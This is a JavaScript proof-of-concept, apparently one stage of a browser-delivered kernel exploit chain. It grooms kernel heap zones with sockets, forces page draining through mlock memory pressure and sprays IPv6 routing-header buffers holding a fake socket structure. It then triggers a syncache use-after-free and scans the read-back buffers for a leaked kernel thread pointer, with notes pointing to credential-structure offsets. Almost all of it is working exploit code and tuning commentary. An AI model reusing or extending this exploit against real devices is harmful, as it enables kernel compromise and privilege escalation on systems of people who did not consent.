// S1 controlled-content cross-cache reclaim — LEAK-ONLY milestone.
// keg_drain confirmed firing under 1.15GB+mlock (finding-webkit-memceiling-reopens-s1.md). This swaps the
// same-zone reclaim (net_s1_xcache) for an IPV6_RTHDR spray carrying the verified fake udpp2p_inpcb template
// (finding-s1-fake-template-verified.md): fake+0x58=0 (benign-bail after the leak, NO fake_so/inp2 deref =>
// no panic from a malformed chain), fake+0x180=1 (the rw_wlock_hard CAS => stores curthread). After the
// duplicate-SYN fire, getsockopt(IPV6_RTHDR) reads each sprayed buffer back; if a slot's +0x180 changed
// 1 -> a kernel pointer, the reclaim LANDED in sc+0x98 and we LEAKED curthread (td).
//
// Flow: ND drain -> NG groom (L1=groom[0] + siblings, fresh contiguous slabs) -> inject1 (sc+0x98=L1 inpcb)
//  -> recv1 (baseline path-ok) -> free whole batch (L1 slab page free) -> NP*128MB mmap+mlock (keg_drain
//  drains L1 page to VM) -> 2s -> RTHDR spray (NR6 bufs, each the fake template; grabs the drained page)
//  -> inject2 (fire: syncache_respond derefs sc+0x98=fake -> CAS fake+0x180) -> getsockopt readback.
// Template places +0x180=1 at K in {0,472,944} (L1 likely at slot 0 of its page; 1/2 as fallback). SAFE-ish:
// if reclaim lands, fake+0x58=0 => benign bail. If it does NOT land, sc+0x98 is stale => fire may panic
// (inherent to firing a UAF; user accepts reboots). Beacons: S1R.

const P = 0x5000, S = 0x1234, Q = 0x6001, P2PUDP = 3658;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const PCHUNK = 0x8000000n;                   // 128 MB
const RN = 127, RLEN = 8 + RN * 16;           // 2040B rthdr (2048 zone, 8 obj/16KB slab — easiest to exhaust)
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const ND = 10, NG = 40, NP = 9, NR6 = 16, NPRIME = 100, NR_UDP = 0;   // NPRIME=100 (expanded ROP) — decide exhaust vs cornering
const SYS_MMAP = 0x1dd, SYS_MLOCK = 0xcb, SYS_SETSOCKOPT = 0x69, SYS_GETSOCKOPT = 0x76;
const DGRAM = 2, MSG_DONTWAIT = 0x80, P2P = 10, AF_INET6_ = 28, LVL_IPV6 = 41, OPT_RTHDR = 51;
const MC_MAP = MAP_PRIVATE | MAP_ANONYMOUS, MC_NOFD = 0xffffffffffffffffn;
const LEAK_OFFS = [0x180, 0x358, 0x530];      // fake+0x180 at K in {0,472,944}; wide scan catches any alignment

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }
function sin(port) {
  const s = malloc(16);
  write8(s, 16); write8(s + 1, AF_INET); write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 1); return s;
}
function injbuf() {
  const b = [0xff, 0x87, (S >> 8) & 0xff, S & 0xff, (P >> 8) & 0xff, P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length); for (let i = 0; i < b.length; i++) write8(p + i, b[i]); return { p, len: b.length };
}
// fake udpp2p_inpcb template as an rt0 rthdr buffer: hdr + addrs; +0x58=0, +0x180=1 (at K alignments)
function fakebuf() {
  const r = malloc(RLEN);
  for (let i = 0; i < RLEN; i += 8) write64(r + i, 0n);
  write8(r + 1, 2 * RN & 0xff); write8(r + 3, RN & 0xff);   // ip6r_len=2N, segleft=N (REQUIRED >0)
  for (const o of LEAK_OFFS) write64(r + o, 1n);            // fake+0x180 = 1 (RW_UNLOCKED) at K in {0,472,944}
  return r;
}

let st = null;

function poc_run() {
  const bk = native_context.stage.backing;
  const sinP = sin(P), sinQ = sin(Q), sinU = sin(P2PUDP), inj = injbuf();
  const rbuf = fakebuf();
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };
  const ts = (ns) => { const t = malloc(16); write64(t, 0); write64(t + 8, ns); return t; };

  // UDP injector + oracle sockets
  const u = sc(SYS_SOCKET, [AF_INET, DGRAM, 0]); u.socket = true; push(u);
  const ubind = sc(SYS_BIND, [0, sinQ, 16]);
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const inj2 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const rcv1 = sc(SYS_RECVFROM, [0, rb1, 64, MSG_DONTWAIT, 0, 0]);
  const rcv2 = sc(SYS_RECVFROM, [0, rb2, 64, MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];
  push(ubind);

  for (let i = 0; i < ND; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // drain allocbucket

  // L1 listener (groom[0]) + NG-1 siblings on fresh contiguous slabs
  const l1 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l1);
  const l1bind = sc(SYS_BIND, [0, sinP, 16]); const l1lis = sc(SYS_LISTEN, [0, 1]); const l1close = sc(SYS_CLOSE, [0]);
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];
  push(l1bind); push(l1lis);
  const grooms = [];
  for (let i = 0; i < NG - 1; i++) { const g = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(g); grooms.push(g); }

  push(inj1); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r1 = push(rcv1);   // inject1 + oracle

  // free the WHOLE groom batch -> L1's slab page fully free (drainable)
  const sl_cl = push(l1close);
  for (const g of grooms) { const c = sc(SYS_CLOSE, [0]); g.forward = [{ to: c, arg: 0 }]; push(c); }

  // PRIME: exhaust the 2048 zone's free objects (held) so the post-drain reclaim spray allocs FRESH pages
  for (let i = 0; i < NPRIME; i++) {
    const s = sc(SYS_SOCKET, [AF_INET6_, DGRAM, 0]); push(s);
    const setopt = sc(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, rbuf, RLEN]);
    s.forward = [{ to: setopt, arg: 0 }]; push(setopt);
  }

  // PRESSURE: NP*128MB wired -> vm_lowmem -> keg_drain drains L1's page to VM
  const mlok = [];
  for (let i = 0; i < NP; i++) {
    const mm = sc(SYS_MMAP, [0, PCHUNK, 3, MC_MAP, MC_NOFD, 0]); const ml = sc(SYS_MLOCK, [0, PCHUNK]);
    mm.forward = [{ to: ml, arg: 0 }]; push(mm); mlok.push(push(ml));
  }
  const tbig = malloc(16); write64(tbig, 2n); write64(tbig + 8, 0n);
  push(sc(SYS_NANOSLEEP, [tbig, 0]));   // 2s under pressure: pagedaemon fires vm_lowmem

  // RECLAIM: IPV6_RTHDR spray of the fake template -> grabs the drained page
  const s6 = [], getret = [], obuf = [], olen = [];
  for (let i = 0; i < NR6; i++) {
    const s = sc(SYS_SOCKET, [AF_INET6_, DGRAM, 0]); push(s);
    const setopt = sc(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, rbuf, RLEN]);
    const ob = malloc(RLEN); const ol = malloc(8); write64(ol, BigInt(RLEN));
    const getopt = sc(SYS_GETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, ob, ol]);
    s.forward = [{ to: setopt, arg: 0 }, { to: getopt, arg: 0 }];
    push(setopt);
    s6.push(s); getret.push(getopt); obuf.push(ob - bk); olen.push(ol - bk);
  }

  // DUAL DETECTOR: udpp2p reclaim + L2 relisten. If L1's slot stayed valid in the keg (page NOT drained),
  // L2's listener regrabs it -> inject2 sends a SYN-ACK -> recv2 FIRES. recv2 silent => page drained here.
  for (let i = 0; i < NR_UDP; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));
  const l2 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l2);
  const l2bind = sc(SYS_BIND, [0, sinP, 16]); const l2lis = sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);

  // FIRE: duplicate SYN -> syncache_respond derefs sc+0x98 = our fake -> CAS fake+0x180
  push(inj2); push(sc(SYS_NANOSLEEP, [ts(30000000), 0])); const sl_r2 = push(rcv2);

  // READBACK: getsockopt each sprayed buffer (after the fire)
  const sl_get = [];
  for (let i = 0; i < NR6; i++) sl_get.push(push(getret[i]));
  const sl_live = push(sc(SYS_GETPID, []));

  st = { sl_r1, sl_cl, sl_r2, sl_l2b, sl_live, mlok, sl_get, obuf, olen, rb2: rb2 - bk };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function Q64(off) { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; }

function poc_main() {
  if (!st) { beacon('S1R', 'state missing'); flush_beacons(); return; }
  let ok = 0; for (const s of st.mlok) if (R(s) === 0) ok++;
  beacon('S1R', `NR6=${NR6} NP=${NP} mlock_ok=${ok}/${NP} recv1=${R(st.sl_r1)} l2bind=${R(st.sl_l2b)} recv2=${R(st.sl_r2)} drain=${R(st.sl_r2) > 0 ? 'NO(recv2-fired)' : 'YES(silent)'} LIVE=${R(st.sl_live)}`);
  flush_beacons();
  // plumbing confirm: buf0 template round-trip (expect @0x180/0x358=1, @0x58=0)
  const b0 = st.obuf[0];
  beacon('S1R', `buf0 getret=${R(st.sl_get[0])} @0x58=0x${Q64(b0 + 0x58).toString(16)} @0x180=0x${Q64(b0 + 0x180).toString(16)} @0x358=0x${Q64(b0 + 0x358).toString(16)}`);
  flush_beacons();
  // WIDE scan: every 8B of every buffer for a kernel-ptr candidate (catches a landed CAS at ANY alignment)
  let leaks = 0;
  for (let i = 0; i < NR6; i++) {
    if (R(st.sl_get[i]) < 0) continue;
    for (let o = 8; o + 8 <= RLEN; o += 8) {
      const v = Q64(st.obuf[i] + o);
      if (v !== 0n && v !== 1n && (v >> 44n) !== 0n) {   // non-0/1 with high bits = kernel ptr candidate
        leaks++;
        beacon('S1R', `LEAK buf=${i} off=0x${o.toString(16)} td?=0x${v.toString(16)}`);
        flush_beacons();
        if (leaks >= 8) break;
      }
    }
    if (leaks >= 8) break;
  }
  beacon('S1R', `VERDICT reclaim=${leaks > 0 ? 'LANDED+LEAK' : 'no-leak'} leaks=${leaks} (td = *(leak); td_ucred=*(td+0x140))`);
  flush_beacons();
}
